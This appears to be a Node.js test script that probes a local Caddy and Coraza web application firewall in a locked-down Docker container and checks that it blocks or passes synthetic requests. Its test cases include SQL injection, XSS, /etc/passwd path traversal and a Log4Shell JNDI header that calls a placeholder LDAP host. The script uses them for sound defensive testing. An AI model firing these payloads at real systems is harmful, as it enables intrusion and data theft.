import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { existsSync, mkdirSync, readFileSync, writeFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { spawnSync } from 'node:child_process';

const directory = resolve('.local/waf-spike');
mkdirSync(directory, { recursive: true });
const image = 'aegis-waf-spike:local';
const container = `aegis-waf-probe-${process.pid}`;

function run(command, args) {
  const result = spawnSync(command, args, {
    encoding: 'utf8',
    maxBuffer: 5 * 1024 * 1024,
  });
  if (result.status !== 0)
    throw new Error(`${command} failed: ${result.stderr}`);
  return result.stdout.trim();
}

async function download(name, url, expectedHash) {
  const target = resolve(directory, name);
  if (!existsSync(target)) {
    const response = await fetch(url, { signal: AbortSignal.timeout(60000) });
    assert.ok(response.ok);
    writeFileSync(target, Buffer.from(await response.arrayBuffer()));
  }
  assert.equal(
    createHash('sha256').update(readFileSync(target)).digest('hex'),
    expectedHash,
  );
  return target;
}

const results = [];
try {
  const archive = await download(
    'crs.tar.gz',
    'https://codeload.github.com/coreruleset/coreruleset/tar.gz/refs/tags/v4.30.0',
    'a4bb3688ef6205b64471a9ccbf0d7b024eb8edf39b97c6f6c0006e7a948f8550',
  );
  await download(
    'coraza.conf-recommended',
    'https://raw.githubusercontent.com/corazawaf/coraza/v3.8.1/coraza.conf-recommended',
    '372f7fde584115d9192d46023e9debd4cd59b62c30e9ca0eddc59bc1d1e63891',
  );
  mkdirSync(resolve(directory, 'crs'), { recursive: true });
  run('tar', [
    '-xzf',
    archive,
    '--strip-components=1',
    '-C',
    resolve(directory, 'crs'),
  ]);
  for (const [name, size] of [
    ['small.pdf', 64],
    ['20m.pdf', 20 * 1024 * 1024],
    ['20m-plus-one.pdf', 20 * 1024 * 1024 + 1],
    ['23m.pdf', 23 * 1024 * 1024],
  ]) {
    const bytes = Buffer.alloc(size, 32);
    bytes.write('%PDF-1.7\nSynthetic compatibility payload\n');
    bytes.write('\n%%EOF\n', bytes.length - 7);
    writeFileSync(resolve(directory, name), bytes);
  }
  run('docker', ['image', 'inspect', image]);
  run('docker', [
    'run',
    '-d',
    '--name',
    container,
    '--read-only',
    '--cap-drop',
    'ALL',
    '--security-opt',
    'no-new-privileges',
    '--user',
    '65534:65534',
    '--tmpfs',
    '/tmp:rw,nosuid,nodev,noexec,size=96m',
    '--memory',
    '512m',
    '--pids-limit',
    '64',
    '--cpus',
    '1',
    '-e',
    'XDG_DATA_HOME=/tmp/data',
    '-e',
    'XDG_CONFIG_HOME=/tmp/config',
    '--mount',
    `type=bind,src=${directory},dst=/spike,readonly`,
    '--mount',
    `type=bind,src=${resolve('infra/spikes/waf/Caddyfile')},dst=/etc/caddy/Caddyfile,readonly`,
    '-p',
    '127.0.0.1::8080',
    image,
    'caddy',
    'run',
    '--config',
    '/etc/caddy/Caddyfile',
    '--adapter',
    'caddyfile',
  ]);
  const endpoint = 'http://' + run('docker', ['port', container, '8080/tcp']);
  for (let attempt = 0; attempt < 30; attempt++) {
    try {
      const ready = await fetch(endpoint + '/ready', {
        signal: AbortSignal.timeout(1000),
      });
      if (ready.ok) break;
    } catch {}
    await new Promise((resolve) => setTimeout(resolve, 250));
  }
  const cases = [
    ['baseline', 200, []],
    [
      'sql-query',
      403,
      ['--get', '--data-urlencode', "search=1' OR '1'='1' --"],
    ],
    [
      'xss-query',
      403,
      ['--get', '--data-urlencode', 'search=<script>alert(1)</script>'],
    ],
    [
      'json-allow',
      200,
      [
        '-H',
        'Content-Type: application/json',
        '--data',
        '{"title":"Synthetic assignment"}',
      ],
    ],
    [
      'json-block',
      403,
      [
        '-H',
        'Content-Type: application/json',
        '--data',
        '{"title":"<script>alert(1)</script>"}',
      ],
    ],
    [
      'multipart-allow',
      200,
      [
        '-F',
        'title=Synthetic assignment',
        '-F',
        `file=@${directory}/small.pdf;type=application/pdf`,
      ],
    ],
    [
      'multipart-block',
      403,
      [
        '--form-string',
        'title=<script>alert(1)</script>',
        '-F',
        `file=@${directory}/small.pdf;type=application/pdf`,
      ],
    ],
    [
      'multipart-20m-browser-style',
      200,
      [
        '-H',
        'Expect:',
        '-F',
        'title=Synthetic assignment',
        '-F',
        `file=@${directory}/20m.pdf;type=application/pdf`,
      ],
    ],
    [
      // 20 MiB exactly is the documented per-file maximum. It must traverse
      // the edge in full, not be exempted from inspection and not be blocked by
      // a false positive.
      'multipart-20m-exact-file-limit',
      200,
      [
        '-H',
        'Expect:',
        '-F',
        `file=@${directory}/20m.pdf;type=application/pdf`,
      ],
    ],
    [
      // One byte over the documented 20 MiB *file* bound, but still inside the
      // 21 MiB whole-request envelope. The edge must carry it: enforcing a
      // 20 MiB WAF ceiling here would refuse legitimate boundary traffic, and
      // the per-file refusal belongs to the application parser (#13), which
      // `pnpm check:edge` proves against the real route. The spike responder has
      // no parser, so 200 is the correct edge-level answer.
      'multipart-20m-plus-one-byte-inside-envelope',
      200,
      [
        '-H',
        'Expect:',
        '-F',
        `file=@${directory}/20m-plus-one.pdf;type=application/pdf`,
      ],
    ],
    [
      'multipart-over-limit',
      413,
      [
        '-H',
        'Expect:',
        '-F',
        `file=@${directory}/23m.pdf;type=application/pdf`,
      ],
    ],
    [
      'malformed-multipart',
      400,
      [
        '-H',
        'Content-Type: multipart/form-data; boundary=absent',
        '--data-binary',
        'malformed synthetic body',
      ],
    ],
    [
      'expect-header-known-limitation',
      403,
      [
        '-H',
        'Expect: 100-continue',
        '-F',
        `file=@${directory}/small.pdf;type=application/pdf`,
      ],
    ],
    [
      'path-traversal-encoded-query',
      403,
      ['--get', '--data-urlencode', 'file=../../../../etc/passwd'],
    ],
    [
      'log4shell-header',
      403,
      ['-H', 'X-Api-Version: ${jndi:ldap://203.0.113.9/a}'],
    ],
  ];
  for (const [name, expected, args] of cases) {
    const actual = Number(
      run('curl', [
        '--silent',
        '--show-error',
        '--connect-timeout',
        '3',
        '--max-time',
        '30',
        '-H',
        'Host: lms.test',
        '-o',
        '/dev/null',
        '-w',
        '%{http_code}',
        ...args,
        endpoint + '/api/spike',
      ]),
    );
    results.push({ name, expected, actual });
    assert.equal(actual, expected, name);
  }
  const imageId = run('docker', [
    'image',
    'inspect',
    image,
    '--format',
    '{{.Id}}',
  ]);
  const leftovers = run('docker', [
    'exec',
    container,
    'sh',
    '-c',
    'find /tmp -name "crz*" -print',
  ]);
  assert.equal(
    leftovers,
    '',
    'Request buffering must not leave temporary files after completed probes',
  );
  writeFileSync(
    resolve(directory, 'result.json'),
    JSON.stringify(
      {
        imageId,
        caddy: '2.11.7',
        connector: '2.6.2',
        coraza: '3.8.1',
        rules: '4.30.0',
        results,
        limitations: [
          'Synthetic upstream only; no TLS or application integration proof.',
          'Expect: 100-continue remains rejected by CRS; no rule bypass added.',
          'Synthetic PDF payloads are not a parser/scanner acceptance test.',
          'The integrated application path, trusted-proxy spoofing, CSP/HSTS and upload envelope are proved separately by `pnpm check:edge` (scripts/edge-checks.mjs).',
        ],
      },
      null,
      2,
    ) + '\n',
  );
  console.log(
    JSON.stringify(
      { status: 'passed-with-known-limitations', results },
      null,
      2,
    ),
  );
} finally {
  spawnSync('docker', ['rm', '-f', container], { stdio: 'ignore' });
}
